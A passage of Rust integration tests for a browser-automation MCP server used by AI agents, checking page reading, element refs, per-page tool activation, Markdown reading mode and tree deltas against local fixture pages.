        json!({"name": "save_workflow", "arguments": {"name": "page-title", "scope": {"prefix": prefix},
            "params": ["title"], "description": "Opens a page by its title", "steps": [
            {"kind": "open", "url": fx.url("/page?title={title}")},
            {"kind": "result", "value": "ok"}
        ]}}),
        &mut changed,
    );
    assert_eq!(saved["isError"], false, "{saved}");
    assert_eq!(changed, 0);
    // A page of that site: its workflows, and the group comes on.
    let opened = rpc(
        "tools/call",
        json!({"name": "open_page", "arguments": {"url": fx.url("/page?title=One"), "then": "read"}}),
        &mut changed,
    );
    let t = text(&opened);
    assert!(
        // What it takes and does, so it can be run without a look at the list first.
        t.contains(
            "your saved workflows for this page: page-title(title) — Opens a page by its title"
        ),
        "{t}"
    );
    assert!(t.contains("turned on for you: workflows"), "{t}");
    assert_eq!(changed, 1);
    let listed = names(&rpc("tools/list", json!({}), &mut changed));
    assert!(listed.contains(&"run_workflow".to_string()), "{listed:?}");
    // Reading more pages turns nothing on: read_pages and the background run's tools are listed from the start (a
    // list that changes in the middle of a task makes the conversation be billed again).
    for title in ["Two", "Three"] {
        let r = rpc(
            "tools/call",
            json!({"name": "open_page", "arguments": {"url": fx.url(&format!("/page?title={title}")), "then": "read"}}),
            &mut changed,
        );
        let t = text(&r);
        assert!(!t.contains("turned on for you"), "{t}");
    }
    assert_eq!(
        changed, 1,
        "the list changed once, for the site's workflows"
    );
    let listed = names(&rpc("tools/list", json!({}), &mut changed));
    assert!(listed.contains(&"read_pages".to_string()), "{listed:?}");
    // Speculative workflows' tools come only with a server started with `--speculative-workflows` (IT-343): this
    // one doesn't list them, doesn't know them by name, and suggests nothing.
    for tool in ["spawn_workflow", "background_run"] {
        assert!(!listed.contains(&tool.to_string()), "{listed:?}");
        let r = rpc(
            "tools/call",
            json!({"name": tool, "arguments": {"run": "x", "items": []}}),
            &mut changed,
        );
        assert_eq!(r["isError"], true, "{r}");
        assert!(text(&r).contains("unknown tool"), "{r}");
    }
    app.quit();
}

/// IT-283: an action's answer saves the look after it. Over MCP, a navigating click with `then: read` answers with
/// the new page's content; a `then` it doesn't know is refused before anything is clicked; a drag answers where the
/// element went (`in [section]`), without what only moved because of it.
#[test]
#[ignore]
fn it283_action_answers_save_the_look() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it283");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut call = |name: &str, arguments: Value| -> (bool, String) {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call",
            "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                let r = &v["result"];
                return (
                    r["isError"] == true,
                    r["content"][0]["text"]
                        .as_str()
                        .unwrap_or_default()
                        .to_string(),
                );
            }
        }
    };
    // The ref on the line that has `what`.
    let ref_of = |text: &str, what: &str| -> u64 {
        let line = text
            .lines()
            .find(|l| l.contains(what))
            .unwrap_or_else(|| panic!("no `{what}` in:\n{text}"));
        line[line.find('[').unwrap() + 1..line.find(']').unwrap()]
            .parse()
            .unwrap()
    };
    let (_, opened) = call("open_page", json!({"url": fx.url("/page?title=Start")}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let next = ref_of(&opened, "link \"next\"");
    // Unknown `then`: refused, nothing clicked.
    let (err, msg) = call("click", json!({"page": page, "ref": next, "then": "text"}));
    assert!(err && msg.contains("unknown `then`"), "{msg}");
    let (_, still) = call("read", json!({"page": page}));
    assert!(!still.contains("# Start-next"), "{still}");
    // `then: read`: the new page's content in the click's answer.
    let (err, clicked) = call("click", json!({"page": page, "ref": next, "then": "read"}));
    assert!(!err, "{clicked}");
    assert!(clicked.contains("navigated to"), "{clicked}");
    assert!(clicked.contains("# Start-next"), "{clicked}");
    // A drag says where the element went, and not what only moved because of it (Ken Ito, pushed up).
    let (_, board) = call("open_page", json!({"url": fx.url("/board")}));
    let board_page = board.split_whitespace().nth(1).unwrap().to_string();
    let ana = ref_of(&board, "\"Ana Ruiz\"");
    let shortlist = ref_of(&board, "region \"Shortlist\"");
    let (err, dragged) = call(
        "drag",
        json!({"page": board_page, "ref": ana, "to_ref": shortlist}),
    );
    assert!(!err, "{dragged}");
    assert!(
        dragged
            .lines()
            .any(|l| l.contains("\"Ana Ruiz\"") && l.contains(&format!("in [{shortlist}]"))),
        "{dragged}"
    );
    assert!(!dragged.contains("Ken Ito"), "{dragged}");
    app.quit();
}

/// IT-284: reading past a cut. Over MCP, `then: read` on a long page says how much was cut and which headings
/// come after; `read` with `find` gives only the parts with the words (a table row under its header row, a
/// definition with its term, each under its heading), a heading's name its section, the most of the words when no
/// part has all, what only the footer says from the whole visible text, and the page's headings when nothing has
/// any; `open_page` takes `find` too (only with `then: read`); `max_bytes: 0` reads all of it.
#[test]
#[ignore]
fn it284_reading_past_a_cut() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it284");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut call = |name: &str, arguments: Value| -> (bool, String) {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call",
            "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                let r = &v["result"];
                return (
                    r["isError"] == true,
                    r["content"][0]["text"]
                        .as_str()
                        .unwrap_or_default()
                        .to_string(),
                );
            }
        }
    };
    let url = fx.url("/manual");
    // Cut: how much, and what comes after.
    let (_, opened) = call("open_page", json!({"url": url, "then": "read"}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    assert!(opened.contains("[… cut at 4 KB of"), "{opened}");
    assert!(
        opened.contains("further on: Attributes · Individual attributes · Methods."),
        "{opened}"
    );
    assert!(opened.contains("read with find"), "{opened}");
    assert!(!opened.contains("`url`"), "{opened}");
    // Words: the row under its header, the term with its definition, each under its heading; not the other rows.
    let (_, found) = call("read", json!({"page": page, "find": "multiple"}));
    assert!(found.starts_with("2 parts with “multiple”:"), "{found}");
    assert!(
        found.contains("## Attributes\n\n| Attribute | Type(s) | Description |"),
        "{found}"
    );
    assert!(
        found.contains("| `multiple` | `email`, `file`, `url` |"),
        "{found}"
    );
    assert!(
        found.contains("### Individual attributes")
            && found.contains("Lets the user enter several values."),
        "{found}"
    );
    assert!(
        !found.contains("`accept`") && !found.contains("Note 3"),
        "{found}"
    );
    // A heading's name: its section.
    let (_, methods) = call("read", json!({"page": page, "find": "Methods"}));
    assert!(
        methods.contains("## Methods") && methods.contains("checkValidity()"),
        "{methods}"
    );
    // Not all of the words: the most of them, and what is nowhere.
    let (_, most) = call("read", json!({"page": page, "find": "multiple nowhere"}));
    assert!(
        most.starts_with("no part has all of “multiple nowhere” (“nowhere” is nowhere on it)"),
        "{most}"
    );
    assert!(most.contains("`url`"), "{most}");
    // Only in the footer (Markdown keeps the main content): found in the whole visible text, said so.
    let (_, footer) = call("read", json!({"page": page, "find": "Lighthouse"}));
    assert!(
        footer.starts_with("1 part with “Lighthouse” (in the page's menus, footer or sidebar"),
        "{footer}"
    );
    assert!(footer.contains("Lighthouse Street 4"), "{footer}");
    // None of them: the page's headings.
    let (_, none) = call("read", json!({"page": page, "find": "zzzz"}));
    assert!(
        none.starts_with("nothing on the page has “zzzz”; its headings: Attributes · Individual attributes · Methods"),
        "{none}"
    );
    // open_page with find: the parts at once (the tab already open comes back).
    let (_, at_once) = call("open_page", json!({"url": url, "find": "checks"}));
    assert!(
        at_once.starts_with("already open:") && at_once.contains("1 part with “checks”:"),
        "{at_once}"
    );
    assert!(at_once.contains("checkValidity()"), "{at_once}");
    let (err, msg) = call(
        "open_page",
        json!({"url": url, "then": "view", "find": "checks"}),
    );
    assert!(err && msg.contains("`find` goes with then=read"), "{msg}");
    // 0: all of it.
    let (_, all) = call("read", json!({"page": page, "max_bytes": 0}));
    assert!(all.contains("`url`") && !all.contains("cut at"), "{all}");
    // A link on the page's own site reads as its path, as in view; a path is no address for open_page, and
    // navigate takes it on the tab's site.
    let (_, start) = call(
        "open_page",
        json!({"url": fx.url("/page?title=Start"), "then": "read"}),
    );
    assert!(start.contains("[next](/page?title=Start-next)"), "{start}");
    let (err, msg) = call("open_page", json!({"url": "/page?title=Start-next"}));
    assert!(err && msg.contains("is a path, not an address"), "{msg}");
    let start_page = start.split_whitespace().nth(1).unwrap().to_string();
    let (err, went) = call(
        "navigate",
        json!({"page": start_page, "url": "/page?title=Start-next", "then": "read"}),
    );
    assert!(
        !err && went.starts_with(&format!("at {}", fx.url("/page?title=Start-next"))),
        "{went}"
    );
    app.quit();
}

/// IT-285: refs name one element for the tab's life. Over MCP, a click that loads another page answers with that
/// page's elements, under new refs; after `then: read` it says the earlier refs are gone. A ref from an earlier
/// page is refused (look again with view), nothing clicked: after a navigation, after going back to a page (a ref
/// of that page acts on the same element or is refused, never on another), and after a reload. A route change
/// without a load (`pushState`) keeps the document: the answer is what changed, and the refs still act.
#[test]
#[ignore]
fn it285_refs_from_an_earlier_page_are_refused() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it285");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut call = |name: &str, arguments: Value| -> (bool, String) {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call",
            "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                let r = &v["result"];
                return (
                    r["isError"] == true,
                    r["content"][0]["text"]
                        .as_str()
                        .unwrap_or_default()
                        .to_string(),
                );
            }
        }
    };
    let ref_of = |text: &str| -> u64 {
        let line = text
            .lines()
            .find(|l| l.contains("link \"next\""))
            .unwrap_or_else(|| panic!("no next link in:\n{text}"));
        line[line.find('[').unwrap() + 1..line.find(']').unwrap()]
            .parse()
            .unwrap()
    };
    let stale = |err: bool, msg: &str| err && msg.contains("look at it again with view");
    let (_, a) = call("open_page", json!({"url": fx.url("/page?title=A")}));
    let page = a.split_whitespace().nth(1).unwrap().to_string();
    let next_a = ref_of(&a);
    // A navigating click: the new page's elements, under new refs.
    let (_, b) = call("click", json!({"page": page, "ref": next_a}));
    assert!(
        b.contains("navigated to") && b.contains("link \"next\""),
        "{b}"
    );
    let next_b = ref_of(&b);
    assert_ne!(next_a, next_b, "{b}");
    // `then: read`: the content, and the refs are said to be gone.
    let (_, c) = call(
        "click",
        json!({"page": page, "ref": next_b, "then": "read"}),
    );
    assert!(c.contains("# A-next-next"), "{c}");
    assert!(c.contains("refs from before it are gone"), "{c}");
    // B's ref on C: refused, nothing clicked.
    let (err, msg) = call("click", json!({"page": page, "ref": next_b}));
    assert!(stale(err, &msg), "{msg}");
    let (_, still) = call("read", json!({"page": page}));
    assert!(
        still.contains("# A-next-next") && !still.contains("# A-next-next-next"),
        "{still}"
    );
    // Back to B: C's ref refused; B's own ref acts on B's link or is refused, never on another element.
    let (_, cv) = call("view", json!({"page": page}));
    let next_c = ref_of(&cv);
    let (err, msg) = call("history", json!({"page": page, "action": "back"}));
    assert!(!err, "{msg}");
    let (_, on_b) = call("read", json!({"page": page}));
    assert!(
        on_b.contains("# A-next") && !on_b.contains("# A-next-next"),
        "{on_b}"
    );
    let (err, msg) = call("click", json!({"page": page, "ref": next_c}));
    assert!(stale(err, &msg), "{msg}");
    let (err, msg) = call("click", json!({"page": page, "ref": next_b}));
    assert!(
        stale(err, &msg) || (!err && msg.contains("navigated to") && msg.contains("A-next-next")),
        "{msg}"
    );
    // Reload: the refs from before are refused; the ones shown after it work.
    let (_, before) = call("view", json!({"page": page}));
    let next_before = ref_of(&before);
    let (err, msg) = call("history", json!({"page": page, "action": "reload"}));
    assert!(!err, "{msg}");
    let (err, msg) = call("click", json!({"page": page, "ref": next_before}));
    assert!(stale(err, &msg), "{msg}");
    let (_, after) = call("view", json!({"page": page}));
    let (err, msg) = call("click", json!({"page": page, "ref": ref_of(&after)}));
    assert!(!err && msg.contains("navigated to"), "{msg}");
    // A route change without a load keeps the document: what changed, not the whole page, and the refs still act.
    let (_, spa) = call("open_page", json!({"url": fx.url("/spa")}));
    let spa_page = spa.split_whitespace().nth(1).unwrap().to_string();
    let ref_named = |text: &str, name: &str| -> u64 {
        let line = text
            .lines()
            .find(|l| l.contains(&format!("button \"{name}\"")))
            .unwrap_or_else(|| panic!("no {name} in:\n{text}"));
        line[line.find('[').unwrap() + 1..line.find(']').unwrap()]
            .parse()
            .unwrap()
    };
    let keep = ref_named(&spa, "Keep");
    let (_, stepped) = call(
        "click",
        json!({"page": spa_page, "ref": ref_named(&spa, "Next step")}),
    );
    assert!(
        stepped.contains("navigated to") && stepped.contains("new or changed"),
        "{stepped}"
    );
    assert!(
        stepped.contains("button \"Done\"") && !stepped.contains("button \"Keep\""),
        "{stepped}"
    );
    let (err, kept) = call(
        "click",
        json!({"page": spa_page, "ref": keep, "then": "read"}),
    );
    assert!(
        !err && kept.contains("kept") && !kept.contains("refs from before"),
        "{kept}"
    );
    app.quit();
}

/// IT-286: acting past the view's cut. Over MCP, a view cut by its budget names the headings of what it left out
/// and says to look with `find`; `view` with `find` gives only the elements with the words in their name or heading
/// (a heading's name: its section's), with refs to act on; no such element says so.
#[test]
#[ignore]
fn it286_elements_past_the_cut() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it286");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut call = |name: &str, arguments: Value| -> (bool, String) {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call",
            "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                let r = &v["result"];
                return (
                    r["isError"] == true,
                    r["content"][0]["text"]
                        .as_str()
                        .unwrap_or_default()
                        .to_string(),
                );
            }
        }
    };
    let (_, opened) = call("open_page", json!({"url": fx.url("/directory")}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    // The form past the cut is offered with its refs (an unnamed one as "a form"); the list's items aren't.
    assert!(
        opened
            .lines()
            .any(|l| l.starts_with("further down, a form: ")
                && l.contains("textbox \"Team name\"")
                && l.contains("button \"Request access\"")),
        "{opened}"
    );
    assert!(!opened.contains("Vendor 0299"), "{opened}");
    assert!(
        opened
            .contains("… more elements past the budget (under: Vendor directory · Request access)"),
        "{opened}"
    );
    assert!(opened.contains("view with find"), "{opened}");
    // The section by its name: its field and its button, with refs; none of the list.
    let (_, found) = call("view", json!({"page": page, "find": "Request access"}));
    assert!(
        found.starts_with("elements with “Request access”:"),
        "{found}"
    );
    let field = found
        .lines()
        .find(|l| l.contains("textbox \"Team name\""))
        .unwrap_or_else(|| panic!("{found}"));
    assert!(found.contains("button \"Request access\""), "{found}");
    assert!(!found.contains("Vendor 0001"), "{found}");
    // Its refs act.
    let field_ref: u64 = field[field.find('[').unwrap() + 1..field.find(']').unwrap()]
        .parse()
        .unwrap();
    let (err, typed) = call(
        "type",
        json!({"page": page, "ref": field_ref, "text": "Nimbus"}),
    );
    assert!(!err, "{typed}");
    let (_, none) = call("view", json!({"page": page, "find": "zzzz"}));
    assert!(none.starts_with("no element has “zzzz”"), "{none}");
    app.quit();
}

/// IT-287: tools only some pages need come on with such a page. Over MCP the default list has no sign_in_field /
/// ask_user_to_fill, upload or dialog; a page with a password field turns `credentials` on, one with a file field
/// `files`, an action that opens a dialog `dialogs` — each told in the answer and with `tools/list_changed`.
#[test]
#[ignore]
fn it287_tools_come_on_with_the_page_that_needs_them() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it287");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut changed = 0;
    let mut rpc = |method: &str, params: Value, changed: &mut usize| -> Value {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["method"] == "notifications/tools/list_changed" {
                *changed += 1;
            } else if v["id"] == id {
                return v["result"].clone();
            }
        }
    };
    let names = |r: &Value| -> Vec<String> {
        r["tools"]
            .as_array()
            .unwrap()
            .iter()
            .map(|t| t["name"].as_str().unwrap().to_string())
            .collect()
    };
    let text = |r: &Value| r["content"][0]["text"].as_str().unwrap().to_string();
    let listed = names(&rpc("tools/list", json!({}), &mut changed));
    for t in ["sign_in_field", "ask_user_to_fill", "upload", "dialog"] {
        assert!(!listed.contains(&t.to_string()), "{t} in {listed:?}");
    }
    let open = |url: String,
                rpc: &mut dyn FnMut(&str, Value, &mut usize) -> Value,
                changed: &mut usize| {
        rpc(
            "tools/call",
            json!({"name": "open_page", "arguments": {"url": url}}),
            changed,
        )
    };
    // A password field.
    let t = text(&open(fx.url("/login"), &mut rpc, &mut changed));
    assert!(t.contains("turned on for you: credentials"), "{t}");
    assert_eq!(changed, 1);
    let listed = names(&rpc("tools/list", json!({}), &mut changed));
    assert!(
        listed.contains(&"sign_in_field".to_string())
            && listed.contains(&"ask_user_to_fill".to_string()),
        "{listed:?}"
    );
    // A file field.
    let t = text(&open(fx.url("/upload"), &mut rpc, &mut changed));
    assert!(t.contains("turned on for you: files"), "{t}");
    assert_eq!(changed, 2);
    // A dialog an action opened.
    let t = text(&open(fx.url("/dialogs"), &mut rpc, &mut changed));
    let page = t.split_whitespace().nth(1).unwrap().to_string();
    let alert = t
        .lines()
        .find(|l| l.contains("button \"alert\""))
        .unwrap_or_else(|| panic!("{t}"));
    let alert: u64 = alert[alert.find('[').unwrap() + 1..alert.find(']').unwrap()]
        .parse()
        .unwrap();
    let t = text(&rpc(
        "tools/call",
        json!({"name": "click", "arguments": {"page": page, "ref": alert}}),
        &mut changed,
    ));
    assert!(
        t.contains("dialog open") && t.contains("turned on for you: dialogs"),
        "{t}"
    );
    assert_eq!(changed, 3);
    let listed = names(&rpc("tools/list", json!({}), &mut changed));
    assert!(listed.contains(&"dialog".to_string()), "{listed:?}");
    let t = text(&rpc(
        "tools/call",
        json!({"name": "dialog", "arguments": {"page": page, "accept": true}}),
        &mut changed,
    ));
    assert!(!t.is_empty());
    app.quit();
}

/// IT-288: a headless session's agent tab that comes back after a restart numbers its elements above the refs it
/// handed out before, so none an agent still holds names another element.
#[test]
#[ignore]
fn it288_ref_floor_survives_a_restart() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--headless", &fx.url("/page?title=Host")]);
    app.wait(None, "finished", 0);
    let refs = |tree: &Value| -> Vec<u64> {
        tree["nodes"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|n| n["ref"].as_u64())
            .collect()
    };
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "refs"}));
    let p = a.ok("page.open", json!({"url": fx.url("/jobs")}))["page"].clone();
    let before = *refs(&a.ok("tree.view", json!({"page": p})))
        .iter()
        .max()
        .unwrap();
    // The session is written on its next tick.
    std::thread::sleep(Duration::from_millis(2500));
    drop(a);
    let profile = app.quit_keep_profile();
    let mut app = App::launch_in(profile, &["--headless"]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "refs"}));
    let pages = a.ok("page.list", json!({}));
    let back = pages["pages"]
        .as_array()
        .unwrap()
        .iter()
        .find(|p| p["url"].as_str().is_some_and(|u| u.contains("/jobs")))
        .unwrap_or_else(|| panic!("the agent's tab didn't come back: {pages}"))["page"]
        .clone();
    let after = refs(&a.ok("tree.view", json!({"page": back})));
    assert!(
        after.iter().all(|r| *r > before),
        "refs from 1 again: before ≤ {before}, after {after:?}"
    );
    app.quit();
}

/// IT-289: a helper call that takes more than 2 s says so in the diagnostic log, with its name, the page, how it
/// ended and how many documents the page committed meanwhile (a look racing a navigation).
#[test]
#[ignore]
fn it289_slow_helper_calls_are_logged() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let opened = Instant::now();
    let p = a.ok("page.open", json!({"url": fx.url("/stall")}))["page"].clone();
    // Into the busy spell: the view waits for it to end.
    std::thread::sleep(Duration::from_millis(1500).saturating_sub(opened.elapsed()));
    a.ok("tree.view", json!({"page": p}));
    let log = app.profile().join("logs/purowser.log");
    let start = Instant::now();
    let line = loop {
        let text = std::fs::read_to_string(&log).unwrap_or_default();
        if let Some(l) = text.lines().find(|l| l.contains("slow helper:")) {
            break l.to_string();
        }
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "no slow helper line in:\n{text}"
        );
        std::thread::sleep(Duration::from_millis(100));
    };
    assert!(
        line.contains(&format!("on {}", p.as_str().unwrap())),
        "{line}"
    );
    assert!(line.contains("documents committed meanwhile: 0"), "{line}");
    app.quit();
}

/// IT-210: node context in `tree.view`: nearest heading (shared `headings` list), form, region, description —
/// enough to tell two "Save" buttons apart.
#[test]
#[ignore]
fn it210_tree_context() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = agent.ok("page.open", json!({"url": fx.url("/context")}))["page"].clone();
    let tree = agent.ok("tree.view", json!({"page": p}));
    let headings: Vec<&str> = tree["headings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|h| h.as_str().unwrap())
        .collect();
    let heading = |n: &Value| n["heading"].as_u64().map(|i| headings[i as usize]);
    let nodes = tree["nodes"].as_array().unwrap();
    let saves: Vec<&Value> = nodes.iter().filter(|n| n["name"] == "Save").collect();
    assert_eq!(saves.len(), 2);
    assert_eq!(
        (heading(saves[0]), saves[0]["form"].as_str()),
        (Some("Profile"), Some("Login"))
    );
    assert_eq!(
        (heading(saves[1]), saves[1]["form"].as_str()),
        (Some("Billing"), Some("billing"))
    );
    let email = node(&tree, "textbox", "Email");
    assert_eq!(email["description"], "Your work address");
    assert_eq!(email["form"], "Login");
    assert_eq!(node(&tree, "link", "Home")["region"], "nav");
    assert!(
        node(&tree, "link", "Home")["heading"].is_null(),
        "nothing precedes the first heading"
    );
    assert_eq!(node(&tree, "link", "Terms")["region"], "footer");
    assert!(
        node(&tree, "link", "Post link")["region"].is_null(),
        "an article's header is not a page region"
    );
    let ok = node(&tree, "button", "OK");
    assert_eq!(ok["region"], "dialog");
    assert_eq!(ok["description"], "Accept all cookies");
    app.quit();
}

/// IT-211: Markdown reading mode (`tree.read format=markdown`) on a golden article: main content only, structure
/// kept, chrome / hidden / dialog parts dropped; a link on the page's own site as its path.
#[test]
#[ignore]
fn it211_markdown_reading_mode() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = agent.ok("page.open", json!({"url": fx.url("/article")}))["page"].clone();
    let md = agent.ok("tree.read", json!({"page": p, "format": "markdown"}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    let expected = GOLDEN_ARTICLE.replace("{base}", fx.url("").trim_end_matches('/'));
    assert_eq!(md, expected.trim_end());
    let cut = agent.ok(
        "tree.read",
        json!({"page": p, "format": "markdown", "max_bytes": 40}),
    );
    assert_eq!(cut["blob"]["media_type"], "text/markdown");
    assert!(cut["text"].as_str().unwrap().len() <= 40);
    // A title the site cut short reads whole when the link's title holds it, and only then.
    let shelf = agent.ok("page.open", json!({"url": fx.url("/cut-titles")}))["page"].clone();
    let md = agent.ok("tree.read", json!({"page": shelf, "format": "markdown"}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(
        md.contains("[A Year in Provence (Provence #1)](/b/1)"),
        "{md}"
    );
    assert!(md.contains("[The Road to ...](/b/2)"), "{md}");
    assert!(md.contains("[Full Moon over …](/b/3)"), "{md}");
    app.quit();
}

const GOLDEN_ARTICLE: &str = r#"# Owls at night

Owls are **silent** hunters with *keen* hearing. See [the owl page](/page?title=Owls) or run `owl --hoot`.

## Species

- Barn owl
  - Pale face
- Snowy owl

1. Listen
2. Wait

| Name | Weight |
| --- | --- |
| Barn | 0.5 kg |
| Eagle \| big | 3 kg |

```
fn hoot() {
    println!("hoo");
}
```

> The owl knows.

![An owl]({base}/owl.png) Photo
by Ada.
"#;

/// IT-212: `tree.view {since}` returns only what changed since that view, and applying it reproduces the full
/// view; an unknown `since` gets the full view.
#[test]
#[ignore]
fn it212_tree_delta() {
    use pw_protocol::methods::TreeViewResult;
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = agent.ok("page.open", json!({"url": fx.url("/widgets")}))["page"].clone();
    let first: TreeViewResult =
        serde_json::from_value(agent.ok("tree.view", json!({"page": p}))).unwrap();

    // Nothing changed: an empty delta.
    let same: TreeViewResult =
        serde_json::from_value(agent.ok("tree.view", json!({"page": p, "since": first.state})))
            .unwrap();
    assert!(
        same.nodes.is_empty() && same.delta.as_ref().unwrap().is_empty(),
        "{same:?}"
    );

    let agree = first
        .nodes
        .iter()
        .find(|n| n.name == "Agree")
        .unwrap()
        .node
        .0;
    agent.ok("act.check", json!({"page": p, "target": {"ref": agree}}));
    let changed: TreeViewResult =
        serde_json::from_value(agent.ok("tree.view", json!({"page": p, "since": same.state})))
            .unwrap();
    let delta = changed.delta.clone().expect("delta");
    assert!(changed.nodes.is_empty());
    assert!(delta.removed.is_empty());
    assert!(
        delta
            .upserted
            .iter()
            .any(|n| n.node.0 == agree && n.state.checked == Some(true)),
        "{delta:?}"
    );
    assert!(
        delta.upserted.len() <= 2,
        "only the checkbox (and focus) changed: {delta:?}"
    );

    let full: TreeViewResult =
        serde_json::from_value(agent.ok("tree.view", json!({"page": p}))).unwrap();
    assert_eq!(pw_protocol::delta::apply(&first.nodes, &delta), full.nodes);

    let stale: TreeViewResult =
        serde_json::from_value(agent.ok("tree.view", json!({"page": p, "since": "s:unknown"})))
            .unwrap();
    assert!(stale.delta.is_none() && !stale.nodes.is_empty());
    app.quit();
}

/// IT-213: open shadow DOM: controls inside shadow roots are listed (with their heading), clickable with trusted
/// input, not wrongly `obscured`, typable; shadow text and slotted content appear in the Markdown reading mode.
#[test]
#[ignore]
fn it213_shadow_dom() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = agent.ok("page.open", json!({"url": fx.url("/shadow")}))["page"].clone();
